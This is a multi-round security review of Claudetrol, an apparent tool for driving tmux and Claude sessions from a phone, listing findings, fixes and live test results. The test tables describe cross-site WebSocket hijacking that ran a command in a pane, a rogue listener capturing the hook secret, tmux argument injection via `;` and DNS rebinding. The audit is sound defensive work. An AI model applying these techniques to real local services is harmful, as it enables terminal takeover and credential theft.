# Claudetrol security review

- **Date:** 2026-12-04 (server review, F1–F13); 2026-12-05 (`web/` review, F14–F17; re-verification of F1–F17 against the fixes, and new findings F18–F21; in round 2, an independent review of B-front's round-1 `web/` changes, F22–F24; then a re-verification of F14–F24 against round 2's fixes, and a review of the new round-2 work, F25–F28); 2026-12-08 (round 3: a review of `692075c`, the status colours and the layout view, F29–F39, §8); 2026-12-27 (round 4: the first review of file sharing and peers, F40–F97, §9); 2026-12-28 (round 5: the planned fixes to F18, F20, F21 and two smaller items, and F100–F107, §10; round 6: the Devices screen and adding Macs, F108–F115, §11)
- **Scope:**
  - Server review: `server/src/*.ts`, `hooks/claudetrol-hook.sh`, `scripts/install-hooks.ts`. Also read for context: `AGENTS.md`, `docs/PROTOCOL.md`, `shared/src/protocol.ts`, `server/src/types.ts`, `web/vite.config.ts`, `web/src/lib/ansi.ts`, `web/src/views/TerminalView.tsx`, `web/index.html`.
  - `web/` review: everything under `web/src`, plus `web/index.html`, `web/public/manifest.webmanifest`, `web/vite.config.ts` and the production build in `web/dist`.
  - Round 2's re-verification: the round-2 changes in `server/`, `scripts/` and `web/` (`git diff 1d522bb 5b5de33`), and P6–P8 in `docs/PROTOCOL.md`.
  - Round 3's review: `git show 692075c`, and the code it newly exposes (§8.1).
  - Round 4's review: file sharing (P16) and peers (P15) at `17d7723`, and the fixes to them (§9.1).
- **Code state:** the server review used the working tree at 18:30 on 2026-12-04 (newest source change 18:14). The `web/` review used the tree at 06:30 on 2026-12-05, before any B-front change. Other groups were still editing, so line numbers may drift.
  - The re-verification (2026-12-05) used server files last changed at 06:28 (`hooks/claudetrol-hook.sh` 06:13, `scripts/install-hooks.ts` 06:25), and the `web/` tree with B-front's changes as of 07:10.
  - The round-2 independent review (§3.6) used commit `1d522bb`. Its links point at the working tree, where the cited lines hadn't moved.
  - Round 2's re-verification (§3.7) used commit `5b5de33`. Its notes, and F25–F28, give line numbers at that commit. Round 3 (status colours and the layout view) began changing `server/` and `web/` after that commit, so some of those lines have since moved. Round 3 is reviewed in §8.
  - Round 3's review (§8) used commit `53f7274`, whose code is `692075c`'s. Its links point at the working tree after its fixes, and it gives the lines before a fix at `53f7274`.
  - The "Where" lines in each original finding point at the code as it was reviewed. The re-verification notes point at the fixed code.
- **Independence.** No agent was running B-front, so the reviewer took that role too, after the `web/` review. Any `web/` change made after 06:30 on 2026-12-05 was written by the reviewer, and someone else should review it. That includes F16's client half and the multi-line confirm for F9. In round 2, a separate reviewer agent did that review (§3.6, F22–F24). It wrote no code: R2-server-core, R2-server-ws and R2-web made round 2's fixes, and the reviewer re-verified them (§3.7). In round 3, sec-server reviewed the server and the shared protocol, and sec-web reviewed `web/`; each fixed its own findings. sec-server then checked sec-web's fixes, but nobody else checked F29 and F30 (§8.1).
- **Method:** a read-only code review, the existing test suite, and live tests against an isolated tmux server (`tmux -L ct-sec`) with a temporary `CLAUDETROL_CONFIG_DIR`. During the review:
  - no existing file was modified;
  - cloudflared was never launched;
  - the default tmux server, `~/.claude` and `~/.config/claudetrol` were never touched.
  - The re-verification used `tmux -L ct-rev`, port 7790, and temporary `CLAUDETROL_CONFIG_DIR`, `HOME` and `CLAUDETROL_SETTINGS_PATH` directories (§3.5).
  - The round-2 review used `tmux -L ct-rev2`, port 7791, and a temporary `CLAUDETROL_CONFIG_DIR` (§3.6).
  - Round 2's re-verification used the same tmux server and port, temporary `CLAUDETROL_CONFIG_DIR`, `HOME` and `CLAUDETROL_SETTINGS_PATH` directories, and headless Chrome with a temporary profile (§3.7). Apart from this document, the only thing it changed in the repo was the build output in `web/dist`, rebuilt with `npm run build` as the coordinator allowed.
  - Round 3's review used `tmux -L ct-night-srv`, port 7796, a temporary `CLAUDETROL_CONFIG_DIR`, and headless Chrome against the in-browser mock (§8.1). Apart from this document, it changed only the code and tests of its fixes, P10 in `docs/PROTOCOL.md`, `SECURITY.md`, and the build output in `web/dist`.
- **Threat model.**
  - **Primary:** a remote attacker who knows the `*.trycloudflare.com` URL but not the token.
  - **Secondary (local):**
    - web pages served on other localhost ports;
    - other macOS users, containers and sandboxed apps on this Mac;
    - agents or tools that can write files in this repo.

## 1. Bottom line

**Update, 2026-12-28 (round 5, §10).** The complete fix for F18, F20's four edge cases and F21's four deferred items are in, and the server now refuses tmux older than 3.0. The cookie from a sign-in on this Mac no longer opens the terminals by itself; it can still read `memes/`. An independent review of the sign-in found nothing that blocks and three Low and five Info findings (F100–F107). F103 (dev server only) and F107 (not seen in any browser) are open and the rest are fixed, F106 only for sign-ins by code; the reviewer re-checked the fixes. The other changes haven't had an independent review. Nothing was tried on real devices (§10.3).

**Update, 2026-12-28 (round 6, §11).** The Devices screen (P19) and adding Macs (P20, P21) had an independent review before their release. It found no way in without a sign-in or a tap on **Allow**, and eight findings (F108–F115). All are fixed except a small part of F113. Nothing was tried with two real Macs or a real tunnel (§11.4).

**Update, 2026-12-27 (round 4, §9).** File sharing and peers have had their first security review. It found two High issues (F50: the name a nearby device gave itself could put received files outside the inbox; F67: one request from the network ended the server), two Medium (F51: an unauthenticated request stalled the server; F60: a message from a peer ended it), fourteen Low and twenty-two Info. The High, Medium and Low ones are fixed, except that F70's fix has only its author's check, F52–F54 and F69 are still possible for someone with several addresses on the network, and F42 can still show a hidden file's size and date. F67 was introduced by one of the fixes. The fixes to these findings were re-checked by the reviewers; a few other fixes from the same day were not (§9.1). Nothing has been tried on real devices (§9.5). The statements below describe rounds 1–3, which didn't cover file sharing or peers.

**Update, 2026-12-13.** F28 and F35–F38 are fixed, and cloudflared is now restarted if it exits (P11). These changes have tests but no independent security review. F18, F33, F34 and F39 are still open. The statements below, and the finding texts, describe the code before these changes.

> [!IMPORTANT]
> **After round 3 (reviewed 2026-12-08, commit `692075c`).** Round 3 gives a remote attacker no way past sign-in: it adds no message type, input path or endpoint. Its four Low findings are fixed, each with tests that fail before the fix (§8):
> - **F29:** a long run of spaces on one screen line stalled the whole server. The code was older than round 3.
> - **F30 and F31:** a permission prompt could show as a red "usage limit".
> - **F32:** a double tap on a card or a layout square could press a quick key in the pane it opened.
>
> Seven Info findings are open (F33–F39), and two of them need a decision from the owner (§7.1, items 10 and 11). F18 and F28 are still open, as after round 2. Nothing needs fixing before a test on a real phone. The suite passes (server: 17 files, 428 tests; `web/`: 11 files, 109 tests), the typecheck is clean, and the production build has no mock code (§8.5).

**After round 2 (re-verified 2026-12-05, commit `5b5de33`).** Every finding is fixed, except F18, which is partly fixed, and the new F28, which is open. A few parts were deferred on purpose; they are listed in §7.1. Nothing needs fixing before a test on a real phone. The suite passes (server: 17 files, 386 tests; `web/`: 7 files, 60 tests), the typecheck is clean, and the production build has no mock code (§3.7).

Still open then, none of it blocking:
- **F18 (Low), partly fixed.** Sessions signed in on this Mac now end after 1 hour idle or 12 hours, and with `--tunnel` the "Open on this Mac" link is printed only on request. Within that window, a program listening on another loopback port can still harvest the cookie and replay it. The complete fix is deferred.
- **F28 (new, Info), open.** Unicode bidi controls in pane titles, directory names and terminal output can reorder the text the phone shows, as in Trojan Source.
- **Deferred** (§7.1): F20's edge cases, four F21 items, tying "Checking…" to the real check, tmux older than 3.0, and two checks that need a real iPhone: sign-out under WebKit, and the home-screen app's cookies. §7.1 also lists an optional wording change (F25) and a server test that's sensitive to timing.

New in round 2, and fixed: **F27 (Low before the fix):** a directory name could forge records in the pane list, for example a fake Claude pane that types into a shell. **F25 and F26 (Info):** slow history pulls; and held screens, subscribe bursts, cancelled history and long titles in `ws.ts`.

**After round 1's fixes (re-verified 2026-12-05, before round 2).** F1–F13 were fixed, and the suite passed (15 files, 340 tests; §3.5). Still open then: F18; F19 and F20, availability regressions introduced by the fixes; F14, F15 and F17 in `web/`; F16's server half; the F21 items; and F22–F24, from the independent review of round 1's `web/` changes (§3.6). Round 2 closed or narrowed all of them.

**Original bottom line (2026-12-04, before the fixes).** I found no way past authentication for the remote attacker:
- The token is 256-bit and compared in constant time. The cookie was an HMAC of the token; since F6's fix it's a random per-login session.
- `/api/hook` refused tunnelled requests. Since F3's fix it's served only on a Unix socket.
- Static serving resists path traversal.
- tmux is driven through `execFile` argv with `--`.

Without the token, a remote attacker could only attack availability: CPU exhaustion (F4) and locking the phone out from a shared IP (F5).

The three Medium findings were local. Each one turned a smaller foothold into control of the terminals, or into reading every prompt:
- **F1:** any web page on any localhost port could drive every pane through the browser's loopback cookie. The fix was one line.
- **F2:** the installed Claude hook ran a file inside this repo. Anything that could write to the repo got code execution in every Claude session, with no prompt.
- **F3:** while Claudetrol wasn't running, the hook still sent every prompt, plus the hook secret, to whatever was listening on the port in a stale `runtime.json` (or on 7777).

**`web/` (added 2026-12-05).** I found no XSS:
- terminal output goes through ansi_up with HTML escaping;
- every other server-supplied string is rendered as React text;
- the built app runs under the CSP with no violations.

The four `web/` findings (F14–F17) are about whether the phone shows the truth:
- **F14:** a production `?mock=1` link shows fake permission prompts on the real origin.
- **F15:** terminal output can plant live links with fake text, or hide text from the phone.

Status is as of round 2's re-verification on 2026-12-05 (§3.7), and for F29–F39 as of round 3's review on 2026-12-08 (§8). The "Where" column gives the lines at review time; for F25–F28, the lines at commit `5b5de33`; for F29–F39, the lines in the working tree after round 3's fixes.

| # | Severity | Status | Finding | Where |
|---|---|---|---|---|
| F1 | Medium | Fixed | WebSocket origin check accepts any loopback origin on any port, so a local page can hijack the WebSocket and run commands | [ws.ts:69](../server/src/ws.ts#L69) |
| F2 | Medium | Fixed | The installed hook runs a script inside the writable repo | [install-hooks.ts:13](../scripts/install-hooks.ts#L13), [:129](../scripts/install-hooks.ts#L129), [:141](../scripts/install-hooks.ts#L141) |
| F3 | Medium (privacy) | Fixed | The hook sends every prompt and the hook secret to whatever owns the port in a stale `runtime.json` | [claudetrol-hook.sh:26-41](../hooks/claudetrol-hook.sh#L26-L41), [index.ts:94-102](../server/src/index.ts#L94-L102) |
| F4 | Low | Fixed | Unauthenticated requests can exhaust the CPU (rate-limiter prune is O(n) per failure; cookie hashing is uncapped) | [auth.ts:43-56](../server/src/auth.ts#L43-L56), [:64-69](../server/src/auth.ts#L64-L69), [:86-92](../server/src/auth.ts#L86-L92) |
| F5 | Low | Fixed | The rate limit is checked before credentials, so anyone sharing the phone's IP can lock it out | [ws.ts:247-248](../server/src/ws.ts#L247-L248), [http.ts:202-211](../server/src/http.ts#L202-L211) |
| F6 | Low | Fixed | The session cookie is static, works on any host and can't be revoked | [auth.ts:42](../server/src/auth.ts#L42), [:72](../server/src/auth.ts#L72) |
| F7 | Low | Fixed | The long-lived token is put in URLs and the QR code | [index.ts:115](../server/src/index.ts#L115), [:126-129](../server/src/index.ts#L126-L129) |
| F8 | Low | Fixed | tmux's parser eats a trailing `;` in input, a latent argument-injection risk | [tmux.ts:87](../server/src/tmux.ts#L87), [:92](../server/src/tmux.ts#L92) |
| F9 | Low | Fixed | Control characters and multi-line input are typed unfiltered | [actions.ts:78-89](../server/src/actions.ts#L78-L89) |
| F10 | Low | Fixed | No Host allow-list, so DNS rebinding reaches the unauthenticated endpoints | [http.ts:154-198](../server/src/http.ts#L154-L198), [ws.ts:233-251](../server/src/ws.ts#L233-L251) |
| F11 | Low | Fixed | Installer: non-atomic write, a lost-update race, and silent replacement of malformed entries | [install-hooks.ts:160](../scripts/install-hooks.ts#L160) |
| F12 | Info | Fixed | No CSP, and in this app an XSS means code execution | [http.ts:154-157](../server/src/http.ts#L154-L157), [TerminalView.tsx:18](../web/src/views/TerminalView.tsx#L18) |
| F13 | Info | Fixed | File modes, hook body read before the secret check, LAN bind, resource growth by authenticated clients | [config.ts](../server/src/config.ts), [http.ts:224-229](../server/src/http.ts#L224-L229) |
| F14 | Low | Fixed | `?mock=1` works in the production build, so a crafted link shows fake panes and fake permission prompts on the real origin | [main.tsx:40-47](../web/src/main.tsx#L40-L47) |
| F15 | Low | Fixed | OSC 8 links in terminal output become live links with spoofable text, and links with other schemes hide their text on the phone | [ansi.ts:82-89](../web/src/lib/ansi.ts#L82-L89), [TerminalView.tsx:16](../web/src/views/TerminalView.tsx#L16), [:64](../web/src/views/TerminalView.tsx#L64) |
| F16 | Low | Fixed | Signed-out handling: a dead cookie is retried every 5 s, there's no sign-out, and 4401 and 429 aren't handled | [store.ts:160-169](../web/src/data/store.ts#L160-L169), [transport.ts:48-49](../web/src/data/transport.ts#L48-L49) |
| F17 | Info | Fixed | Debug global, program-controlled pane titles, hard-wired proxy target, Vite dev-server CORS | [data/index.ts:28-30](../web/src/data/index.ts#L28-L30), [vite.config.ts:6](../web/vite.config.ts#L6) |
| F18 | Low | Fixed (2026-12-28; `memes/` still readable) | A program listening on another loopback port can harvest the loopback cookie and replay it with a forged Origin (residual of F1) | [auth.ts:209](../server/src/auth.ts#L209), [ws.ts:273-281](../server/src/ws.ts#L273-L281), [index.ts:136](../server/src/index.ts#L136) |
| F19 | Low | Fixed | Regression from F7's fix: a server started as a background job stops at the first keystroke in its terminal | [index.ts:147-150](../server/src/index.ts#L147-L150) |
| F20 | Low | Fixed (edge cases closed 2026-12-28) | Regression from F13's fix: one history reply over 16 MiB drops a client that is reading normally | [ws.ts:214-223](../server/src/ws.ts#L214-L223), [:347-351](../server/src/ws.ts#L347-L351) |
| F21 | Info | Fixed (deferred items 2026-12-28) | Smaller items from the re-verification: SIGHUP cleanup, installer edge cases, link previews using up codes, no absolute session lifetime, and others | see [F21](#f21--smaller-items-from-the-re-verification) |
| F22 | Low | Fixed | After "Send N lines", the quick keys slide under the finger, so a double tap types `3` or Ctrl-C into the pane | [Composer.tsx:152](../web/src/controls/Composer.tsx#L152), [:202-229](../web/src/controls/Composer.tsx#L202-L229) |
| F23 | Info | Fixed | Accessibility: the rate-limit countdown is re-announced every second, focus falls to `body`, and the confirm buttons are 36 px tall | [ConnectionBanner.tsx:80](../web/src/controls/ConnectionBanner.tsx#L80), [:100-107](../web/src/controls/ConnectionBanner.tsx#L100-L107), [Dashboard.tsx:136-162](../web/src/views/Dashboard.tsx#L136-L162) |
| F24 | Info | Fixed, except "Checking…" and two iPhone checks | Smaller notes from the independent review: a held Ctrl+Enter passes the confirm, a double tap sends an extra Enter, sign-out on iOS, and others | see [F24](#f24--smaller-notes-from-the-independent-review) |
| F25 | Info | Fixed (trade-offs accepted) | Round 2: a history reply of up to 8 MiB on a slow link tripped the app's own 45 s silence watchdog and 20 s ack timeout, so slow pulls reconnected or failed | [store.ts:30](../web/src/data/store.ts#L30), [:312](../web/src/data/store.ts#L312), [:335](../web/src/data/store.ts#L335), [:512-521](../web/src/data/store.ts#L512-L521) |
| F26 | Info | Fixed | Round 2: held-back screens were never resent, subscribe bursts weren't held back, queued history ran for closed sockets, and titles had no length cap | [ws.ts:261-285](../server/src/ws.ts#L261-L285), [:370-382](../server/src/ws.ts#L370-L382), [:401-407](../server/src/ws.ts#L401-L407), [tmux.ts:51-57](../server/src/tmux.ts#L51-L57) |
| F27 | Low | Fixed | Round 2: a directory name holding `\x1f` or a newline could forge or rewrite records in the pane list, for example a fake Claude pane that types into a shell | [tmux.ts:12-20](../server/src/tmux.ts#L12-L20), [:63-99](../server/src/tmux.ts#L63-L99), [:118-128](../server/src/tmux.ts#L118-L128) |
| F28 | Info | Fixed (2026-12-13) | Unicode bidi controls in pane titles, directory names and terminal output can reorder the text the phone shows (Trojan Source) | [PaneCard.tsx:60](../web/src/views/PaneCard.tsx#L60), [:65](../web/src/views/PaneCard.tsx#L65), [FocusView.tsx:111](../web/src/views/FocusView.tsx#L111), [:272](../web/src/views/FocusView.tsx#L272), [ansi.ts:110](../web/src/lib/ansi.ts#L110) |
| F29 | Low | Fixed | Round 3: a long run of spaces in one screen line stalled the whole server for seconds per capture (a quadratic trim, in the code since `1d522bb`) | [status.ts:189](../server/src/status.ts#L189), [poller.ts:195-198](../server/src/poller.ts#L195-L198) |
| F30 | Low | Fixed | Round 3: a limit-like line above a permission dialog, which the model can choose, made the prompt look like a usage limit; and a prompt reported by the hooks carried the last turn's alert | [status.ts:144-151](../server/src/status.ts#L144-L151), [:197-206](../server/src/status.ts#L197-L206), [poller.ts:443-446](../server/src/poller.ts#L443-L446) |
| F31 | Low | Fixed | Round 3: in the web app an alert outranked "needs input": a waiting prompt showed red and the header didn't count it, while the title, badge and buzz did | [panes.ts:51-77](../web/src/lib/panes.ts#L51-L77), [:97-130](../web/src/lib/panes.ts#L97-L130), [layoutMap.ts:103-110](../web/src/lib/layoutMap.ts#L103-L110) |
| F32 | Low | Fixed | Round 3: the second tap of a double tap on a card or a layout square pressed a quick key in the pane the first tap opened | [nav.ts:28-36](../web/src/views/nav.ts#L28-L36), [guards.ts:37-47](../web/src/controls/guards.ts#L37-L47) |
| F33 | Info | Open (accepted) | Round 3: text on the screen can show a false alert on an idle pane, keep an old one, or hold back a status change | [status.ts:92-136](../server/src/status.ts#L92-L136), [poller.ts:51-53](../server/src/poller.ts#L51-L53) |
| F34 | Info | Open (owner decision) | Round 3: the layout view keeps three localStorage keys, with session names and the user's symbols, after sign-out; the review said there was no web storage | [decor.ts:76-170](../web/src/lib/decor.ts#L76-L170), [dashView.ts:6-27](../web/src/views/dashView.ts#L6-L27) |
| F35 | Info | Fixed, except across tmux restarts (2026-12-13) | Round 3: decor is keyed by tmux target, not by pane, so a symbol can move to another pane | [decor.ts:1-2](../web/src/lib/decor.ts#L1-L2), [LayoutView.tsx:159](../web/src/views/LayoutView.tsx#L159), [:171](../web/src/views/LayoutView.tsx#L171) |
| F36 | Info | Fixed (2026-12-13) | Round 3: in a zoomed tmux window the squares overlap | [layoutMap.ts:53-79](../web/src/lib/layoutMap.ts#L53-L79), [tmux.ts:11-14](../server/src/tmux.ts#L11-L14) |
| F37 | Info | Fixed (2026-12-13) | Round 3: label lookups on plain objects; an alert kind of `__proto__` would blank the app (the server can't send one) | [panes.ts:69](../web/src/lib/panes.ts#L69), [:94](../web/src/lib/panes.ts#L94) |
| F38 | Info | Fixed (2026-12-13) | Round 3: new surfaces for F28's bidi controls: session names in the layout view, the squares' labels, the user's symbols and `alert.text` | [LayoutView.tsx:132](../web/src/views/LayoutView.tsx#L132), [:240](../web/src/views/LayoutView.tsx#L240), [status.ts:116](../server/src/status.ts#L116) |
| F39 | Info | Open | Round 3: smaller notes: an unused field, status shown by colour alone on the squares, no Sign out in the layout view, and no answer buttons on cards (keep it so) | see [F39](#f39--smaller-notes-round-3) |

## 2. Focus areas at a glance

| Focus area | Status | After the fixes (2026-12-05; round 3: 2026-12-08) | Verdict (2026-12-04) | Findings |
|---|---|---|---|---|
| Auth bypass: the `/auth` token flow, the cookie, timing-safe compares | Fixed | Random per-login sessions bound to the Host, with logout, idle expiry and, since round 2, an absolute lifetime: 30 days, or 12 hours (1 hour idle) for sessions signed in on this Mac. A request without a Host matches no session. Links carry one-time 10-minute codes, never the token. Deferred: a link-preview-safe `/auth` (F21). | No bypass: 256-bit token, constant-time compares, HMAC cookie. The weak spots are how long credentials live and where they get exposed. | F6, F7, F18, F21 |
| Rate-limit evasion via `cf-connecting-ip` / `x-forwarded-for` | Fixed | Valid credentials skip the limiter and wrong cookies count. The table is bounded, IPv6 is keyed by /64, and `cf-connecting-ip` is trusted only from loopback peers. Since round 2 a bare `/auth` isn't counted, and a 401 or 429 to a request with a wrong `ct_auth` clears it, so a stale cookie counts once (F16, F21). | Can't be spoofed through Cloudflare, and XFF is ignored. IPv6 address rotation evades the per-IP limit, which doesn't matter for brute force. But the limiter is itself a DoS vector and a lockout tool. | F4, F5, F16 |
| WebSocket origin and cookie checks, cross-site WebSocket hijacking | Fixed | The Origin must equal the Host, and the Host is allow-listed. A program listening on another loopback port still receives the loopback cookie, but can't open the socket with it: since round 5, `/ws` also needs a key that only the app's own origin holds (F18, §10). Such a session lasts at most 12 hours (1 hour idle), and a refused upgrade doesn't renew it. | Remote origins are refused, but **any loopback origin on any port is accepted**. | F1, F10, F18 |
| `/api/hook` reachable through the tunnel | Fixed | `/api/hook` is served only on a 0600 Unix socket, and over TCP it's 404. The hook never uses TCP. | Blocked: `cf-*` or XFF headers → 403, loopback peers only, and the secret is required. The hook *client* leaks to a stale port. | F3, F10 |
| Static file path traversal | No finding | Re-checked after the fixes (R24): nothing outside `web/dist` is served. | Not exploitable. | — |
| tmux argument injection (pane ids, key names, input text) | Fixed | A trailing `;` is escaped, pane ids and key names are strict, and control characters are stripped. | None today: argv only, `--` before text, allow-lists, known-pane check. tmux eats a trailing `;`, and control characters pass through. | F8, F9 |
| tmux pane-list parsing (round 2) | Fixed | tmux replaces control characters in the four text fields, and the parser accepts only records framed by a random per-call nonce, with validated fixed fields and duplicate ids dropped. A directory name can no longer forge pane records (F27). Round 3's three new fixed fields (`pane_left`, `pane_top` and `window_active`) are checked the same way (§8.4). | Missed: the parser split on `\n` and `\x1f`, and a directory name can hold both. | F27 |
| DoS: large messages, many subscriptions, slow clients | Fixed | Unauthenticated work is cheap and bounded, and queues and buffers are capped. Round 2 fixed both regressions: the server never reads its terminal (F19), and a history reply is trimmed to 8 MiB, while only a client's own backlog can get it dropped (F20). Held screens are resent once a backlog drains (F26), and slow history pulls finish (F25). Edge cases are in §7.1. | Bounded for authenticated clients. Unauthenticated CPU use is the weak point. | F4, F13, F19, F20, F25, F26 |
| Secrets in logs, argv, the Referer header, `runtime.json` | Fixed | Only one-time codes are printed, and SIGINT, SIGTERM and, since round 2, SIGHUP remove `runtime.json` and the hook socket. Single-line input still passes through tmux argv (F13, accepted). | The hook secret is not in argv, requests aren't logged, and `no-referrer` is set. The token is printed and sits in URLs, and `runtime.json` outlives the server. | F3, F7, F13, F21 |
| Hook script injection, and the installer's edits to `settings.json` | Fixed | The hook runs a 0500 copy in the 0700 config dir, and the installer writes atomically. Since round 2 the installer checks that it can write before changing anything, `--dry-run` writes nothing, and it warns when the hook socket path would be too long. Deferred: the hook still forwards the whole body (F21). | The script validates its inputs and the installer quotes the path correctly. The problems are where the script lives and the non-atomic write. | F2, F11, F21 |
| `web/`: server- and terminal-derived strings in the DOM (title, cwd, command, event messages, ack errors, `document.title`, ANSI output with OSC 8 links) | Fixed (F28 open) | OSC 8 links are stripped before ansi_up and render as plain text, and ansi_up can't emit a link (F15). Titles are capped at 256 code points, and the tmux target, which a program can't change, now also shows in the focus tab and in toasts (F17, F26). New: bidi controls can reorder the text shown (F28). | Only terminal output becomes HTML, through ansi_up with escaping; everything else is React text. No XSS. OSC 8 links are live, and can hide text. Pane titles are program-controlled. | F15, F17, F26, F28 |
| `web/`: `dangerouslySetInnerHTML` | Fixed | Still the two sinks fed by `renderAnsiLines` with `escape_html = true`. OSC 8 is stripped first, and `url_allowlist` is an empty null-prototype object, so no `<a>` can come out (F15, V3). | Two sinks, both fed by `renderAnsiLines` with `escape_html = true`. | F15 |
| `web/`: `?mock=1` and crafted links | Fixed | The mock, its flags and `__ctMock` exist only on the dev server. The production build has no mock code, and `?mock=1`, `signedOut=1` and `limited=1` do nothing there (V1, V2). | The mock ships in the production build and runs from a link. Hash routes only select known panes. | F14 |
| `web/`: localStorage, sessionStorage, PWA and service-worker caching | Fixed (F34 open) | Still no service worker. Since round 3, the layout view keeps three localStorage keys (the view picked, the user's symbols, and tmux targets, which include session names), validated on every read and left after sign-out (F34). Since round 5 a sign-in on this Mac also stores its key, `ct_key`, which sign-out removes (§10). Signing out, or being signed out, now clears panes, scrollback, drafts and toasts; round 2 confirmed it live (W22), and again after its fixes (V13). | No web storage, no IndexedDB, no service worker. Drafts live in memory, but stay there after the session ends. | F16, F34 |
| `web/`: Vite proxy config | Fixed | The dev proxy still keeps the Host (no `changeOrigin`), so F1's check holds (W12, W13). Since round 2 its port comes from `CLAUDETROL_PORT`, with `strictPort`, and the dev server's CORS is off (F17). | Keeps `Host` (no `changeOrigin`), so F1's strict check holds in dev. The target is hard-wired; the dev server's CORS lets other localhost ports read the app's source. | F17 |
| `web/`: sign-out, signed-out handling and the multi-line confirm (round 2) | Fixed | Correct against P3–P5, with no stuck state, leaked retry or double send (§3.6). Round 2 fixed F22, F23 and most of F24 (V12, V13). Open: "Checking…" isn't tied to the real check, and two checks need a real iPhone (F24). | Not reviewed then: written on 2026-12-05. | F22, F23, F24 |
| Screen-status parsing and alerts (round 3) | Fixed (F33 open) | `parseStatus` trims each line in linear time (F29). Only the usage-limit dialog carries an alert, and an alert goes out only with the state the screen was read with (F30, P10). Text on an idle pane can still show a false alert (F33, accepted). | Not reviewed then: alerts were added in round 3 (`692075c`). The quadratic trim (F29) was already there, and was missed. | F29, F30, F33 |
| `web/`: status colours, counts and the layout view (round 3) | Fixed (F34–F39 open) | A pane that needs input is yellow, and counted as needing input, everywhere (F31). Opening a pane holds its controls for 450 ms (F32). No new HTML sink, and stored decor is validated on every read (§8.4). Open: storage after sign-out (F34), decor keyed by target (F35), zoomed windows (F36), label lookups (F37), bidi surfaces (F38) and notes (F39). | Not reviewed then: added in round 3 (`692075c`). | F31, F32, F34–F39 |

## 3. Method and evidence

### 3.1 Test suite

`cd server && npx vitest run`:
- **First run:** 223/224 passed. One e2e test failed: "sends multi-line input as one bracketed paste then submits" timed out waiting for a fresh message.
- **Second run (18:30):** 12 files, **234/234 passed**.

The failure looks flaky, or was caused by the concurrent edits. Keep an eye on it.

**Re-verification (2026-12-05):** 15 files, **340/340 passed**, including that e2e test. The run had `TMUX` unset, and a temporary `HOME`, config dir and settings path. `npm run typecheck` is clean for the server and for `web/`.

**Round 2 (2026-12-05, commit `5b5de33`):** the root `npm test` now runs both suites. Server: 17 files, **386/386 passed**. `web/`: 7 files, **60/60 passed**. `npm run typecheck` is clean. One run by the coordinator, made while the reviewer's live tests were loading the machine, failed `server/test/poller.test.ts` "polls by interest…" (at least 8 polls expected in 300 ms, 7 seen). `poller.ts` and that test haven't changed since `1d522bb`, and the test passed on every rerun. So it's a timing-sensitive test from before round 2, not a regression (§7.1).

**Round 3 (2026-12-08):** the root `npm test`, with round 3's fixes in the working tree: server 17 files, **428/428 passed**; `web/` 11 files, **109/109 passed**. `npm run typecheck` is clean, and `npm run build` succeeds (§8.5).

### 3.2 Live tests (isolated)

**Setup.**
- `tmux -L ct-sec`, with pane `%0` running `zsh -f` and pane `%1` running a byte logger.
- A temporary `CLAUDETROL_CONFIG_DIR`.
- The server on `127.0.0.1:47791` with `--socket ct-sec`.
- Cloudflare simulated by setting its headers by hand.

Everything was torn down afterwards.

**Versions:** tmux 3.7, Node v22.22.3, ws 8.23.1, Vite 8.4.1, ansi_up 6.0.6, macOS 27.0.

| ID | Test | Result |
|---|---|---|
| A0 | valid `/auth?token=` | 303 → `/`; `Set-Cookie: ct_auth=<64 hex>; Path=/; HttpOnly; SameSite=Lax; Max-Age=2592000` |
| A1 | 15 bad tokens, a new `cf-connecting-ip` each time | all 401, never 429 |
| A2 | bad tokens, the same `cf-connecting-ip` | 10 × 401, then 429 |
| A3 | bad tokens, `x-forwarded-for` rotated, no `cf-connecting-ip` | 10 × 401, then 429 (XFF is ignored for keying) |
| B1 / B2 | from a rate-limited IP: a valid-cookie upgrade; a valid-token `/auth` | 429; 429 |
| C1–C3 | 50 bad cookies on `/api/session`, 30 bad-cookie upgrades, then one bad `/auth` from the same IP | all 401, including that `/auth`, so cookie failures are never counted |
| D | valid cookie, Host `127.0.0.1:47791`, Origin `http://127.0.0.1:3000`, `http://localhost:8080` or `http://[::1]:1234` | 101 for all three; `http://evil.example` and `null` → 403 |
| D\* | through Origin `http://127.0.0.1:3000`: `input` `echo CSWSH_$((6*7))` with submit to `%0` | the pane printed `CSWSH_42` |
| E | Origin `https://evil.trycloudflare.com`, Host `victim.trycloudflare.com` | 403 (control with a matching origin → 101) |
| F | Host `rebind.attacker.example:47791` | `/healthz` 200, `/` 200; a same-origin upgrade with no cookie → 401 |
| G | `/api/hook`: with `cf-ray`; with XFF; no secret; wrong secret; valid secret; valid secret plus a rebinding Host | 403; 403; 403; 403; 204; 204 |
| H1 | input `ls;`, then input `;`, to the byte logger | received `ls`; then nothing |
| H2 | input `MARK\x0f\x1b[201~\x03\x04END` | received byte for byte |
| H3 | `echo CTRLO_$((6*7))\x0f` with `submit:false` into `zsh -f` | ran and printed `CTRLO_42` |
| H4 | pane `%0;run-shell`; key `-t` | "unknown pane"; "keys: invalid key: -t" |
| H5 | direct: `tmux -L ct-sec send-keys -l -- 'x;' display-message -p …` | the second tmux command ran |
| H6 | direct: a bracketed paste containing `ESC[201~` | tmux 3.7 rewrote it as a literal `^[[201~`, so no breakout |
| H7 | direct: `paste-buffer -p` of two lines into `/bin/bash --norc` (bash 3.2) | the first line ran without Enter |
| H8 | direct: the proposed F8 escape applied to `x;`, `;`, `a\;`, `find . -exec rm {} \;`, `no-semicolon` | all arrived unchanged; without the escape, `x;` → `x` and `{} \;` → `{} ;` |
| J | a 1.5 MiB WebSocket frame | connection closed with 1009 |
| K | SIGINT, then inspect the config dir | `runtime.json` still present, holding the dead pid |
| L | a rogue listener on the stale port; run the hook with a UserPromptSubmit body | the listener received the prompt, `transcript_path`, `cwd` and the 64-hex hook secret |
| M | the real Vite 8.4.1 proxy (no `changeOrigin`) in front of a stub | the backend saw `Host: localhost:5199` and `Origin: http://localhost:5199`, and the same for 127.0.0.1 |

D and D\* used a scripted client that sends the Origin and Cookie a same-site browser page would send. That browsers really do attach a loopback cookie across ports comes from RFC 6265 §8.5 and SameSite's port-blind definition of "same site", not from a browser run.

### 3.3 Benchmarks (read-only, no server)

`createAuth().recordFailure()` with distinct IPv6 addresses:

| Entries in the failures map | Cost per failed `/auth` |
|---|---|
| 1k | 0.035 ms |
| 5k | 0.128 ms |
| 10k | 0.254 ms |
| 20k | 0.638 ms |
| 30k | 1.212 ms (≈ 40 ns per entry) |

`createAuth().isAuthed(cookieHeader)`:

| Cookie header | Cost |
|---|---|
